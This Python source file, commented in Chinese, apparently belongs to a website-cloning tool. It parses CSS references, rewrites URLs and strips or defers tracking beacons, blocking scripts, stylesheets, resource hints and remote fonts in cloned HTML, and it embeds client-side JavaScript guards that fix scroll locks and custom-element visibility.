# ---------------------------------------------------------------------------
# CSS 递归解析(url() / @import 双语法 / mask-image / image-set)
# ---------------------------------------------------------------------------
# CSS 三条引用正则都以 re.I 字面量开头(url( / @import / image-set(), IGNORECASE
# 让 sre 无法做前缀快速扫描, 1MB 样式表每趟 10~20ms。改为: 在小写化副本里用
# str.find 定位锚点(C 层子串查找), 只在锚点处 match —— 匹配起点必然是锚点,
# 与 finditer 的"最左、非重叠"语义逐位一致。前提: 小写化不改变字符下标且
# 锚点的大小写不敏感匹配只涉及 ASCII —— Unicode re.I 下 i 还与 İ/ı、s 与 ſ
# 互配, 且 İ.lower() 是 2 个字符; 文本含这三个字符时整体回落 finditer。
_CSS_FOLD_TRAPS = ("\u0130", "\u0131", "\u017f")


def _css_lowered(text: str):
    if any(ch in text for ch in _CSS_FOLD_TRAPS):
        return None
    return text.lower()


def _ci_finditer(pattern, text: str, lowered, anchor: str):
    if lowered is None:
        yield from pattern.finditer(text)
        return
    pos = lowered.find(anchor)
    while pos >= 0:
        m = pattern.match(text, pos)
        if m:
            yield m
            pos = lowered.find(anchor, max(m.end(), pos + 1))
        else:
            pos = lowered.find(anchor, pos + 1)


def parse_css_refs(css_text: str, base_url: str):
    """提取 CSS 内所有引用, 严格基于该 CSS 自身的远程 URL 拼接相对路径。"""
    refs, seen = [], set()
    candidates = []

    lowered = _css_lowered(css_text)
    for match in _ci_finditer(CSS_URL_RE, css_text, lowered, "url("):
        candidates.append(match.group(2))  # 覆盖 background/mask/-webkit-mask 等
    for match in _ci_finditer(CSS_IMPORT_RE, css_text, lowered, "@import"):
        candidates.append(match.group("u1") or match.group("u2"))
    for match in _ci_finditer(CSS_IMAGE_SET_RE, css_text, lowered, "image-set("):
        inner = match.group(1)
        for part in re.split(r"\s*,\s*", inner):
            token = part.strip()
            token_match = re.match(
                r"""(?:url\(\s*)?['"]?([^'")\s]+)""", token)
            if token_match:
                candidates.append(token_match.group(1))

    for raw in candidates:
        raw = raw.strip().strip("'\"").strip()
        if not raw or raw in seen or raw.startswith(ASSET_SKIP_PREFIXES):
            continue   # 已收录的原始引用无论如何都会被跳过: 先查重, 免去重复 urljoin
        absolute = _urljoin(base_url, raw)
        if absolute.startswith(("http://", "https://")) and raw not in seen:
            seen.add(raw)
            refs.append((raw, absolute))
    return refs


# ---------------------------------------------------------------------------
# 工具
# ---------------------------------------------------------------------------
def slugify(path: str) -> str:
    text = re.sub(r"[^a-zA-Z0-9]+", "_", (path or "").strip("/")).strip("_")
    return text[:60] or "home"


def _trie_regex(keys) -> str:
    """字面量集合 → 前缀树正则(子分支优先、词尾可选在后 = 同起点取最长匹配)。

    与按长度降序的扁平交替 `k1|k2|...` 匹配结果逐位一致: 两者都在最左起点
    取最长命中的键; 但前缀树每个位置只沿一条字符路径前进, 不再对上千个
    备选逐一试配(本地化替换表 ~1200 键时提速一个数量级)。"""
    trie = {}
    for key in keys:
        node = trie
        for ch in key:
            node = node.setdefault(ch, {})
        node[""] = True

    def emit(node):
        end = "" in node
        kids = [(ch, sub) for ch, sub in node.items() if ch != ""]
        if not kids:
            return ""
        alts = []
        singles = []
        for ch, sub in sorted(kids):
            chain = [ch]
            while "" not in sub and len(sub) == 1:   # 单链压缩: 递归深度 = 分叉数
                (nxt, sub), = sub.items()
                chain.append(nxt)
            tail = emit(sub)
            if tail or len(chain) > 1:
                alts.append(re.escape("".join(chain)) + tail)
            else:
                singles.append(ch)   # 叶子字符合并为字符类
        if singles:
            alts.append(re.escape(singles[0]) if len(singles) == 1
                        else "[" + "".join(re.escape(c) for c in singles) + "]")
        body = alts[0] if len(alts) == 1 and not end else "(?:" + "|".join(alts) + ")"
        if end:
            body = (body if body.startswith("(?:") else "(?:" + body + ")") + "?"
        return body

    return emit(trie)


_REPL_CACHE: dict = {}   # 同一替换表在多页/多 JS 文件间复用编译结果


def _replacement_matcher(pairs):
    key = tuple(pairs)
    hit = _REPL_CACHE.get(key)
    if hit is not None:
        return hit
    mapping = dict(pairs)
    olds = [old for old, _ in pairs]
    lengths = [len(o) for o in olds]
    pattern = None
    if "" not in mapping and all(a >= b for a, b in zip(lengths, lengths[1:])):
        try:
            pattern = re.compile(_trie_regex(olds))
        except (RecursionError, re.error, OverflowError):   # 病态超深前缀树
            pattern = None
    if pattern is None:   # 非降序/含空键/病态: 保持旧语义(按列表顺序首个命中)
        pattern = re.compile("|".join(re.escape(old) for old in olds))
    if len(_REPL_CACHE) >= 8:
        _REPL_CACHE.clear()
    _REPL_CACHE[key] = hit = (pattern, mapping)
    return hit


def _html_escaped_pairs(pairs: list) -> list:
    """HTML 用替换表: 原表 + 键中 & 换成 &amp; 的变体, 仍按长度降序。

    浏览器序列化 DOM 时属性值里的 & 一律写成 &amp;(src/srcset/href 的查询串、
    CDN 图片处理参数 `@base@tag=imgScale&F=webp&w=..`), 原表只有字面 URL,
    这类引用整体漏改写、离线沙箱里外链被拦成空白。JS/CSS 文本不经序列化, 不用此表。"""
    extra = [(k.replace("&", "&amp;"), v) for k, v in pairs
             if "&" in k and "&amp;" not in k]
    if not extra:
        return pairs
    merged = dict(pairs)
    for k, v in extra:
        merged.setdefault(k, v)
    return [(k, merged[k]) for k in sorted(merged, key=len, reverse=True)]


def apply_replacements(text: str, pairs) -> str:
    """单趟正则替换全部 URL 变体(pairs 需按长度降序)。"""
    if not pairs:
        return text
    pattern, mapping = _replacement_matcher(pairs)
    return pattern.sub(lambda m: mapping.get(m.group(0), m.group(0)), text)


# 埋点/广告信标: 渲染驱动回补不回源(真实语料里修复回补 20~65s 多数耗在这类请求上, 每轮带随机参数
# 都"不同", 负缓存挡不住; 它们是 1x1 像素或计数接口, 回补进来也不改变画面)。只按通用形态识别,
# 不认具体站点: 路径段是常见上报动词, 或主机名首段是常见上报子域, 或「图片扩展名 + 超长查询串」。
_BEACON_SEG = re.compile(r"(?:^|/)(?:log|logs|logger|track|tracker|tracking|beacon|pixel|collect|"
                         r"stat|stats|statistics|report|monitor|ping|pv|uv|click|impression|analytics|"
                         r"metrics|telemetry|rum|gtag|ga|adx?|ads|adserver|eclick|cm)(?:$|[/.])", re.I)
_BEACON_HOST = re.compile(r"^(?:track|tracker|tracking|log|logs|stat|stats|analytics|metrics|telemetry|"
                          r"beacon|pixel|collect|eclick|click|pos|ad|ads|adx|cm|data|report|mon|monitor)"
                          r"[0-9-]*\.", re.I)


def beacon_like(url: str) -> bool:
    try:
        parts = urlsplit(url)
    except ValueError:
        return False
    host = (parts.hostname or "").lower()
    path = parts.path or "/"
    if _BEACON_HOST.match(host):
        return True
    if _BEACON_SEG.search(path):
        return True
    ext = path.rsplit(".", 1)[-1].lower() if "." in path.rsplit("/", 1)[-1] else ""
    return ext in ("gif", "jpg", "jpeg", "png", "bin", "") and len(parts.query) >= 120


# 交付产物部署性能守卫: 落盘前把"未本地化的阻塞 <script src>"去阻塞化。 -----------
# 根因(cgnpc 562 复盘): 采集时就 404/被跳过的外链计数脚本(cmsHitsCount.js)与跨域埋点图标
# (govicon.js)仍留在交付 HTML 里作经典阻塞脚本。本地部署时它们本地无文件 → 走 Flask 反代兜底
# 回源(timeout 20s)或直连一个远端慢主机, 经典脚本在解析期阻塞, 首屏被拖到 20s+。
# 评分口径一直量不到: 离线渲染的 route guard 对非本地请求一律瞬时 abort, 而交付产物是等 20s。
# 通用处置(不认具体站点, 只按形态): 已本地化(/static/、相对影子路径、data:)的保持不动;
# 其余绝对/根相对未捕获的阻塞脚本 —— 埋点/计数/信标形态整条删除, 其余补 async, 使其永不阻塞首屏。
_SCRIPT_SRC_TAG_RE = re.compile(
    r"<script\b(?P<attrs>[^>]*?)\bsrc\s*=\s*(?P<q>[\"'])(?P<src>.*?)(?P=q)(?P<rest>[^>]*)>",
    re.I | re.S)

# 计数器/统计脚本的通用命名形态(不认具体站点): hitcount / viscount / pvcount / cmsHits 等。
_HITCOUNT_HINT = re.compile(
    r"(?:hit|visit|view|page)s?[-_]?count|count[-_]?(?:hit|visit|view|pv|uv)|cmshits", re.I)


def _script_src_is_localized(src: str, local_root=None) -> bool:
    """落盘后由静态服务器直接命中、不触发反代回源的引用形态。
    local_root: 克隆工作区根目录; 给出时, 根相对路径在工作区里确有同路径文件(运行时原路径镜像 /
    影子落盘)也算已本地化 —— 它由静态服务器直接命中, 不是部署隐患。"""
    s = (src or "").strip()
    if not s:
        return True   # 空 src 不发请求
    low = s.lower()
    if low.startswith(("data:", "blob:", "about:", "javascript:", "#")):
        return True
    if low.startswith(("http://", "https://", "//")):
        return False   # 绝对/协议相对: 未被本地化(本地化会改成 /static 根相对)
    if s.startswith("/"):
        # 根相对: /static/ 是内容寻址的已捕获资源; 其余根相对路径(/cgnhit/... 等)只有工作区里
        # 确有同路径文件才是本地的, 否则落盘无文件, 必走反代兜底
        if low.startswith("/static/"):
            return True
        return _local_file_exists(local_root, s)
    return True        # 页面目录相对路径: 影子文件随包落盘, 静态直通


def _local_file_exists(local_root, root_rel: str) -> bool:
    """根相对引用(去掉查询串/片段)在工作区里是否有同路径文件。"""
    if local_root is None or root_rel.startswith("//"):
        return False
    rel = re.split(r"[?#]", root_rel, maxsplit=1)[0].lstrip("/")
    if not rel or rel.endswith("/") or ".." in rel.split("/"):
        return False
    try:
        return (Path(local_root) / rel).is_file()
    except (OSError, ValueError):
        return False


def neutralize_deploy_hazard_scripts(html: str, page_host: str = "", local_root=None) -> str:
    """交付 HTML 去阻塞: 未本地化的阻塞 <script src> 不得挡首屏(删埋点 / 其余转 async)。
    按原路径镜像落盘的同源脚本(工作区里有同路径文件)是本地的, 保持同步执行: 给它补 async 会改变
    执行时机/次序 —— 解析期「插入型」脚本变成解析后才跑, 重放去重守卫(只管解析期)挡不住,
    内容整段重复(example.com: /s.js 被补 async, 交互版正文出现两遍, 交互轨 70.8)。"""
    if "<script" not in html.lower():
        return html

    def _repl(m):
        src = m.group("src")
        if _script_src_is_localized(src, local_root):
            return m.group(0)
        attrs = m.group("attrs") or ""
        rest = m.group("rest") or ""
        flags = (attrs + " " + rest).lower()
        if "async" in flags or "defer" in flags:
            return m.group(0)   # 本就非阻塞
        abs_url = src if src.lower().startswith(("http://", "https://")) else (
            "https:" + src if src.startswith("//") else "https://_rel_/" + src.lstrip("/"))
        # 埋点/计数/信标形态: 部署后只会回源打点, 不改画面 → 整条移除
        if beacon_like(abs_url) or _HITCOUNT_HINT.search(src):
            return ""
        # 其余未捕获阻塞脚本(可能是跨域库/未采到的应用脚本): 转 async, 保留 best-effort
        # 执行但不再阻塞解析与首屏; 配合反代短超时+多线程, 后台 404 代价可控。
        return f"<script{attrs} src={m.group('q')}{src}{m.group('q')}{rest} async>"

    return _SCRIPT_SRC_TAG_RE.sub(_repl, html)


# 渲染阻塞样式表(举一反三, 全语料 554 页复盘: 未本地化的阻塞 <link rel=stylesheet> 59 处/45 站,
# 是脚本那一类的 4 倍; 44 处是根相对但原站也 404 的路径, 15 处跨域)。样式表阻塞的是**首次绘制**:
# 部署后浏览器白屏等它加载/失败, 走反代兜底就是等满超时。未被捕获的样式表, 评分渲染时也没有它,
# 克隆画面不依赖它 —— 改为异步加载(media=print + onload 还原), 到了就生效, 到不了不挡首屏。
_LINK_TAG_RE = re.compile(r"<link\b(?P<attrs>[^>]*)>", re.I | re.S)
_ATTR_RE_CACHE = {}


def _attr(attrs: str, name: str):
    rx = _ATTR_RE_CACHE.get(name)
    if rx is None:
        rx = _ATTR_RE_CACHE[name] = re.compile(
            r"\b" + name + r"\s*=\s*(?:\"([^\"]*)\"|'([^']*)'|([^\s>]+))", re.I)
    m = rx.search(attrs)
    if not m:
        return None
    return next((g for g in m.groups() if g is not None), "")


def neutralize_deploy_hazard_styles(html: str, local_root=None) -> str:
    """交付 HTML: 未本地化的渲染阻塞样式表改为异步加载(不挡首次绘制)。"""
    if "stylesheet" not in html.lower():
        return html

    def _repl(m):
        attrs = m.group("attrs") or ""
        rel = (_attr(attrs, "rel") or "").lower()
        if "stylesheet" not in rel.split() and rel != "stylesheet":
            return m.group(0)
        href = _attr(attrs, "href")
        if href is None or _script_src_is_localized(href, local_root):
            return m.group(0)
        if "data-clone-async-css" in attrs.lower():
            return m.group(0)
        media = _attr(attrs, "media")
        restore = (media or "all").replace("'", "\\'")
        # 去掉原 media(若有), 换成 print + onload 还原
        new_attrs = re.sub(r"\s*\bmedia\s*=\s*(?:\"[^\"]*\"|'[^']*'|[^\s>]+)", "", attrs, flags=re.I)
        return (f"<link{new_attrs} media=\"print\" "
                f"onload=\"this.media='{restore}'\" data-clone-async-css>")

    return _LINK_TAG_RE.sub(_repl, html)


# 资源提示与外部 iframe(全语料: 未本地化 preload/prefetch 275 处/121 站, preconnect/dns-prefetch
# 1010 处/239 站, 跨域 iframe 168 处/92 站)。提示类标签只是"预热", 指向未本地化地址时部署后只会
# 多发一轮回源/外联请求(抢带宽、泄露访问), 删掉不影响任何渲染; 跨域 iframe(视频/地图/广告)无法
# 本地化, 补 loading=lazy 让它不与首屏资源抢加载(评分渲染本就拦截外联, 画面不变)。
_IFRAME_TAG_RE = re.compile(r"<iframe\b(?P<attrs>[^>]*)>", re.I | re.S)


def neutralize_deploy_hints(html: str) -> str:
    """删未本地化的 preload/prefetch/modulepreload 与所有 preconnect/dns-prefetch; 外部 iframe 懒加载。"""
    low = html.lower()
    if "<link" in low:
        def _link(m):
            attrs = m.group("attrs") or ""
            rel = (_attr(attrs, "rel") or "").lower().split()
            if not rel:
                return m.group(0)
            if "preconnect" in rel or "dns-prefetch" in rel:
                return ""
            if any(r in rel for r in ("preload", "prefetch", "modulepreload", "prerender")):
                href = _attr(attrs, "href")
                if href is not None and not _script_src_is_localized(href):
                    return ""
            return m.group(0)
        html = _LINK_TAG_RE.sub(_link, html)
    if "<iframe" in low:
        def _iframe(m):
            attrs = m.group("attrs") or ""
            src = _attr(attrs, "src")
            if src is None or _script_src_is_localized(src):
                return m.group(0)
            if re.search(r"\bloading\s*=", attrs, re.I):
                return m.group(0)
            return f"<iframe{attrs} loading=\"lazy\">"
        html = _IFRAME_TAG_RE.sub(_iframe, html)
    return html


# 远程字体(全语料: 本地化后的 CSS 里仍有 10 万条 url(https://...) 字体切片引用, 99% 集中在采集时
# ConnectTimeout 的字体 CDN)。浏览器按 unicode-range 懒请求切片, 每片默认 font-display:auto =
# 文字先隐形(FOIT)最多 3s 等字体 —— 部署在连不上该 CDN 的环境里, 整页文字"闪白"数秒。
# 通用处置: @font-face 的 src 含未本地化 url() 且未声明 font-display 时补 font-display:swap,
# 文字立即以回退字体显示, 字体到了再换; 字体到不了画面与评分渲染(拦截外联)一致。
_FONTFACE_RE = re.compile(r"@font-face\s*\{(?P<body>[^{}]*)\}", re.I | re.S)
_CSS_REMOTE_URL_RE = re.compile(r"url\(\s*[\"']?(?P<u>[^\"')\s]+)", re.I)


def fontface_swap_for_remote(css: str) -> str:
    """CSS 文本: 含未本地化 src 的 @font-face 补 font-display:swap(已声明的不动)。返回新 CSS。"""
    if "@font-face" not in css.lower():
        return css

    def _repl(m):
        body = m.group("body")
        if re.search(r"font-display\s*:", body, re.I):
            return m.group(0)
        urls = [u.strip() for u in _CSS_REMOTE_URL_RE.findall(body)]
        if not any(not _script_src_is_localized(u) for u in urls):
            return m.group(0)
        # 浏览器实际取用的是最后一条 src 里首个受支持格式的 url(): 它已本地化时, 后面留着远程地址的
        # 兜底格式(字体按需下载不取)永不请求, 不必改 font-display
        srcs = list(_FF_SRC_RE.finditer(body))
        if srcs:
            for entry in _split_top_commas(srcs[-1].group(1)):
                um = _FF_URL_RE.search(entry)
                if not um:
                    continue
                u = (um.group(1) or um.group(2) or um.group(3) or "").strip()
                if _font_entry_supported(entry, u):
                    if _script_src_is_localized(u):
                        return m.group(0)
                    break
        sep = "" if body.rstrip().endswith(";") or not body.strip() else ";"
        return "@font-face{" + body.rstrip() + sep + "font-display:swap;}"

    return _FONTFACE_RE.sub(_repl, css)


_STYLE_BLOCK_RE = re.compile(r"(<style\b[^>]*>)(.*?)(</style>)", re.I | re.S)


def neutralize_deploy_fonts(html: str) -> str:
    """交付 HTML 内联 <style> 里的远程 @font-face 补 font-display:swap。"""
    if "@font-face" not in html.lower():
        return html
    return _STYLE_BLOCK_RE.sub(lambda m: m.group(1) + fontface_swap_for_remote(m.group(2)) + m.group(3), html)


def neutralize_deploy_hazards(html: str, page_host: str = "", local_root=None) -> str:
    """交付 HTML 去阻塞总入口: 阻塞脚本 + 渲染阻塞样式表 + 资源提示/外部 iframe + 远程字体 swap。"""
    if not DEPLOY_LOCAL_PATH_AWARE:
        local_root = None
    return neutralize_deploy_fonts(neutralize_deploy_hints(neutralize_deploy_hazard_styles(
        neutralize_deploy_hazard_scripts(html, page_host, local_root), local_root)))


# 交付去阻塞认工作区里按原路径落盘的文件(开关 CLONER_DEPLOY_LOCAL_PATH_AWARE=0 回到只认 /static/)
DEPLOY_LOCAL_PATH_AWARE = os.environ.get("CLONER_DEPLOY_LOCAL_PATH_AWARE", "1") != "0"


def deploy_hazard_audit(html: str, page_host: str = "", local_root=None) -> dict:
    """部署隐患审计(评分口径之外的交付侧度量): 仍会阻塞首屏的未本地化脚本/样式数、
    未本地化引用总数、涉及的外部主机。写入任务 stats, 语料跑分汇总, 让交付侧也被量到。"""
    blocking_scripts, blocking_styles, uncaptured = 0, 0, 0
    hosts = set()
    if not DEPLOY_LOCAL_PATH_AWARE:
        local_root = None
    for m in _SCRIPT_SRC_TAG_RE.finditer(html):
        src = m.group("src")
        if _script_src_is_localized(src, local_root):
            continue
        uncaptured += 1
        flags = ((m.group("attrs") or "") + " " + (m.group("rest") or "")).lower()
        if "async" not in flags and "defer" not in flags:
            blocking_scripts += 1
        h = (urlsplit(src if "://" in src else "https:" + src).hostname or "") if src.lower().startswith(
            ("http://", "https://", "//")) else ""
        if h and h != (page_host or "").lower():
            hosts.add(h)
    for m in _LINK_TAG_RE.finditer(html):
        attrs = m.group("attrs") or ""
        rel = (_attr(attrs, "rel") or "").lower()
        if "stylesheet" not in rel:
            continue
        href = _attr(attrs, "href")
        if href is None or _script_src_is_localized(href, local_root):
            continue
        uncaptured += 1
        if "data-clone-async-css" not in attrs.lower() and (_attr(attrs, "media") or "all") != "print":
            blocking_styles += 1
        if href.lower().startswith(("http://", "https://", "//")):
            h = urlsplit(href if "://" in href else "https:" + href).hostname or ""
            if h and h != (page_host or "").lower():
                hosts.add(h)
    return {"blocking_scripts": blocking_scripts, "blocking_styles": blocking_styles,
            "uncaptured_refs": uncaptured, "external_hosts": sorted(hosts)}


# 重放去重守卫(交互轨通用): 冻结 DOM 已含页面脚本运行后的结果, 交互版再执行一遍同步脚本时,
# 「插入型」脚本(insertAdjacentHTML / appendChild 追加组件、轮播复制幻灯片等)会把同样的内容再插一次,
# 页面出现成段重复(example.com 交互轨 70.4 / 保真轨 100 即此类)。守卫在所有页面脚本之前挂钩 DOM
# 插入 API, 只标记**解析期间(readyState=loading, 即同步经典脚本重放)由脚本新建并插入**的元素(移动已在
# 文档中的节点不算; DOMContentLoaded 之后的异步/模块脚本插入一律不管——苹果类页面会先插新节点、稍后再
# 移除旧节点, 提前去重会两边都丢, 实测 airpods-pro 交互轨 70.5→48); 若被标记元素在同一父节点
# 下有相同(outerHTML, 忽略引擎自加的 data-cb/data-cv/data-cssom/data-clone-* 属性)且未被标记的兄弟——即冻结 DOM 里已有的同一份——则移除这份重放副本。
# 框架水合/重渲染会先移除旧节点, 不会留下"旧的仍在"的孪生, 因而不受影响。
# 克隆页运行时滚动锁守卫: 站点脚本在已序列化(脚本跑过)的 DOM 上重跑, 把弹层/抽屉当作"已打开"去水合,
# 不等用户任何动作就给 html/body 写 overflow:hidden + position:fixed|absolute 的锁(allbirds 手机端 body 运行后
# 多出 overflow:hidden;position:absolute;inset:0, 原站运行后 body 无内联样式)。页面加载后 12s 内、用户还没有
# 任何激活手势时写上的锁, 一律撤掉; 用户点开菜单后的锁不管。「手势」= 守卫自己在捕获阶段听到的可信
# pointerdown/keydown/touchstart/wheel(不用 navigator.userActivation: Playwright 的 evaluate 带 userGesture, 引擎评分/探针
# 一调 evaluate 它就为真, 守卫在评分里形同虚设, 真机上却生效 —— 评分看不到的修复不可信)。
SCROLL_UNLOCK_GUARD_JS = r"""<script data-clone-preview="scroll-unlock">(function(){try{if(window.__cloneUnlock)return;window.__cloneUnlock=1;var T0=Date.now(),LOCK=/^(overflow(?:-[xy])?|position|inset|top|right|bottom|left|height|width|padding-right|touch-action|overscroll-behavior(?:-[xy])?|scrollbar-gutter)$/i;function active(){return !!window.__cloneUserAct;}if(!window.__cloneActHook){window.__cloneActHook=1;['pointerdown','keydown','touchstart','wheel'].forEach(function(t){try{addEventListener(t,function(e){if(e.isTrusted)window.__cloneUserAct=1;},{capture:true,passive:true});}catch(e){}});}function strip(el){if(!el)return;var st=el.getAttribute('style')||'';if(!/(?:^|;)\s*overflow(?:-y)?\s*:\s*(?:hidden|clip)\b/i.test(st))return;var keep=[],parts=st.split(';'),n=0;for(var i=0;i<parts.length;i++){var d=parts[i],m=d.match(/^\s*([a-z-]+)\s*:\s*([\s\S]*)$/i);if(!m){if(d.trim())keep.push(d.trim());continue;}var k=m[1].toLowerCase(),v=m[2].trim();var lock=LOCK.test(k)&&!(k==='position'&&!/^(fixed|absolute)/i.test(v))&&!(k==='height'&&!/^(100%|100vh|100dvh|unset|auto|initial)$/i.test(v))&&!(k==='width'&&!/^(100%|100vw|unset|auto)$/i.test(v));if(lock)n++;else keep.push(k+': '+v);}if(!n)return;busy=1;try{if(keep.length)el.setAttribute('style',keep.join('; '));else el.removeAttribute('style');}finally{busy=0;}window.__cloneUnlocked=(window.__cloneUnlocked||0)+n;}var busy=0,mo=new MutationObserver(function(rs){if(busy||active()||Date.now()-T0>12000){try{mo.disconnect();}catch(e){}return;}for(var i=0;i<rs.length;i++){var t=rs[i].target;if(t===document.documentElement||t===document.body)strip(t);}});function arm(){try{mo.observe(document.documentElement,{attributes:true,attributeFilter:['style']});if(document.body)mo.observe(document.body,{attributes:true,attributeFilter:['style']});}catch(e){}strip(document.documentElement);strip(document.body);}if(document.body)arm();else document.addEventListener('DOMContentLoaded',arm);setTimeout(function(){try{mo.disconnect();}catch(e){}},12500);}catch(e){}})();</script>"""

# 未定义自定义元素守卫(通用): Web Components 站常用 `x-foo:not(:defined){display:none}` 防闪烁, 组件脚本定义后才显示。
# 克隆以声明式影子根(<template shadowrootmode>)交付内容, 组件脚本被水合剥离/加载失败时元素永远 :not(:defined),
# 内容明明在 DOM 里却整块隐藏(Top1000 ibm.com: c4d-table-of-contents 等被隐藏, 评分 29.6)。
# 页面上存在"带影子根却未定义"的自定义元素时, 删掉各样式表(含影子根内、构造样式表)里的 :not(:defined) 选择器;
# 组件脚本若之后照常定义, 只少了加载前的防闪烁, 稳态不变。
# 采集时已定义(data-cv-def)的自定义元素在克隆页未定义: 把 :not(:defined) 改写为 :not(:defined):not([data-cv-def]),
# 裸 :defined 改写为 :is(:defined,[data-cv-def]) —— 按采集时的定义态匹配; 无标记元素语义不变(采集时也未定义的照旧)。
# 采集时带影子根的组件(data-cv-def="s")在这里没有影子根(MHTML 回放不保留影子树)时不改写: 组件内容已丢,
# 站点的未定义占位样式反而更接近原尺寸(archive.org 保真轨)。
# 只改写 selectorText, 不删规则; WeakSet 记已处理规则保证幂等; 文档/影子根/构造样式表都覆盖, load 后再补两轮(异步样式表)。
_DEFINED_STATE_CORE = r"""function(){var n=0;try{if(!document.querySelector('[data-cv-def]:not(:defined)'))return 0;var hs=document.querySelectorAll('[data-cv-def="s"]');for(var h=0;h<hs.length;h++){if(!hs[h].shadowRoot)return 0;}var NOT=/:not\(\s*:defined\s*\)/gi,BARE=/:defined/gi,done=window.__cloneDefDone||(window.__cloneDefDone=(typeof WeakSet==='function'?new WeakSet():null));var rw=function(t){return t.replace(NOT,'\u0001').replace(BARE,':is(:defined,[data-cv-def])').replace(/\u0001/g,':not(:defined):not([data-cv-def])');};var fix=function(sh){var c=0;try{var rs=sh.cssRules;for(var i=0;i<rs.length;i++){var r=rs[i];if(done&&done.has(r))continue;if(r.selectorText&&r.selectorText.indexOf(':defined')>=0){var t=rw(r.selectorText);if(t!==r.selectorText){r.selectorText=t;c++;}if(done)done.add(r);}else if(r.cssRules&&r.cssRules.length){c+=fix(r);}}}catch(e){}return c;};var out=[document],q=[document];while(q.length){var rt=q.pop(),els=rt.querySelectorAll?rt.querySelectorAll('*'):[];for(var i=0;i<els.length;i++){var sr=els[i].shadowRoot;if(sr){out.push(sr);q.push(sr);}}}for(var k=0;k<out.length;k++){var a=out[k].styleSheets||[],b=out[k].adoptedStyleSheets||[];for(var j=0;j<a.length;j++)n+=fix(a[j]);for(var m=0;m<b.length;m++)n+=fix(b[m]);}window.__cloneDefFixed=(window.__cloneDefFixed||0)+n;}catch(e){}return n;}"""
DEFINED_STATE_GUARD_JS = ('<script data-clone-preview="defined-guard">(function(){try{if(window.__cloneDefG)return;window.__cloneDefG=1;var run='
                          + _DEFINED_STATE_CORE + ";if(document.readyState==='loading')document.addEventListener('DOMContentLoaded',run);else run();"
                          "addEventListener('load',function(){run();setTimeout(run,800);setTimeout(run,2500);});}catch(e){}})();</script>")
# 禁脚本页(保真轨 MHTML 回放)由驱动侧 evaluate 执行同一逻辑
DEFINED_STATE_FIX_JS = "() => (" + _DEFINED_STATE_CORE + ")()"

UNDEFINED_ELEMENT_GUARD_JS = r"""<script data-clone-preview="undefined-guard">(function(){try{if(window.__cloneUndef)return;window.__cloneUndef=1;var RX=/:not\(\s*:defined\s*\)/i;function fix(sh){var n=0;try{var rs=sh.cssRules;for(var i=rs.length-1;i>=0;i--){var r=rs[i];if(r.selectorText&&RX.test(r.selectorText)){var keep=r.selectorText.split(',').filter(function(x){return !RX.test(x);});if(keep.length){r.selectorText=keep.join(',');}else{sh.deleteRule(i);}n++;}else if(r.cssRules&&r.cssRules.length){n+=fix(r);}}}catch(e){}return n;}function roots(){var out=[document],q=[document];while(q.length){var r=q.pop(),els=r.querySelectorAll?r.querySelectorAll('*'):[];for(var i=0;i<els.length;i++){var sr=els[i].shadowRoot;if(sr){out.push(sr);q.push(sr);}}}return out;}function stale(){var els=document.querySelectorAll(':not(:defined)');for(var i=0;i<els.length;i++){if(els[i].shadowRoot&&els[i].tagName.indexOf('-')>0)return true;}return false;}function run(){try{if(!stale())return;var rs=roots(),n=0;for(var i=0;i<rs.length;i++){var r=rs[i],a=r.styleSheets||[],b=r.adoptedStyleSheets||[];for(var j=0;j<a.length;j++)n+=fix(a[j]);for(var k=0;k<b.length;k++)n+=fix(b[k]);}window.__cloneUndefFixed=(window.__cloneUndefFixed||0)+n;}catch(e){}}if(document.readyState==='loading')document.addEventListener('DOMContentLoaded',run);else run();addEventListener('load',function(){run();setTimeout(run,800);setTimeout(run,2500);});}catch(e){}})();</script>"""

# 网页字体展示策略放宽(通用): @font-face{font-display:optional|fallback} 下, 字体没在首帧(optional 约 100ms /
# fallback 3s)前到位, 浏览器就整页按后备字体排到底, 之后字体 loaded 也不再换(qwik 克隆手机端 41/100 双峰: 两张
# Poppins 都 loaded, 却按后备字体行高排版; 原站有 CDN 预热/预加载, 首帧前到位)。克隆是离线交付, 字体从本地盘
# 加载, 首帧前到不到位看运气; 真机看原站的稳态是网页字体, 所以改为 swap: 迟到也换上。
_FONT_DISPLAY_RE = re.compile(r"(font-display\s*:\s*)(optional|fallback)\b", re.I)
_FONT_DISPLAY_RE_B = re.compile(rb"(font-display\s*:\s*)(optional|fallback)\b", re.I)


def relax_font_display(text):
    """str 或 bytes 中的 font-display:optional|fallback → swap。"""
    if isinstance(text, bytes):
        return _FONT_DISPLAY_RE_B.sub(rb"\1swap", text)
    return _FONT_DISPLAY_RE.sub(r"\1swap", text)


# 克隆页运行时内容守卫(通用): 站点脚本在已序列化的 DOM 上重跑, 框架水合失配后按"客户端渲染"重建组件, 数据接口
# 在克隆里拿不到就把已经渲染好的一整块拆掉(allbirds 手机端 Best Sellers 轮播 394px 整块被 Vue 移除, 页脚被
# 换成空网格)。守卫在所有页面脚本之前挂钩 DOM 移除 API(removeChild/remove/replaceChild/replaceChildren/
# innerHTML/textContent): 加载后 12s 内、用户没有任何激活手势时, 移除一块 ≥100px 高的已连接元素, 先量下它和
# 父元素的高; 600ms 后若该块没有被放回文档、父元素又真的塌掉了被移除块 60% 以上的高度(即不是"拆了再换一份"),
# 就把原块放回原位(先按原前一个兄弟定位, 它不在了才按原后一个: 站点脚本会把埋点/沙箱容器挪到 body 开头, 单按后兄弟定位曾把 739px 页脚放到 main 之前)(父元素下已有同签名、高度相近的孪生块 = 先插新再删旧的替换, 不放回)。放回后一直看着(不限时): 父元素后来又长回来(异步数据到了 / 滚到视口才挂载, 新内容补上), 再把放回的
# 旧块撤掉, 避免双份(allbirds 轮播: Vue 先插入空壳、图片到了/swiper 初始化后才长高, 父元素 childList 不再变 —— 用
# ResizeObserver 盯父元素尺寸 + 子树变动兜底; 曾与放回块并存 394px×2)。
# 同类兄弟成批丢失(CONTENT_KEEP_GROUP): 横向列表/轮播的条目被拆时父元素不变矮, 上面的"塌高"判据看不见(allbirds
# Best Sellers: 序列化 12 张卡, Vue 在克隆里按 1 条数据水合, 把其余 11 张当多余节点删掉)。同一父元素下 ≥3 个同签名
# 兄弟在窗口内被删、幸存的同签名兄弟不到被删数的 1/3 → 按原顺序放回(与幸存者文案逐字相同的不放, 免重复);
# 之后父元素里脚本自己又渲染出一半以上数量的同类条目(数据到了) → 撤掉放回的。
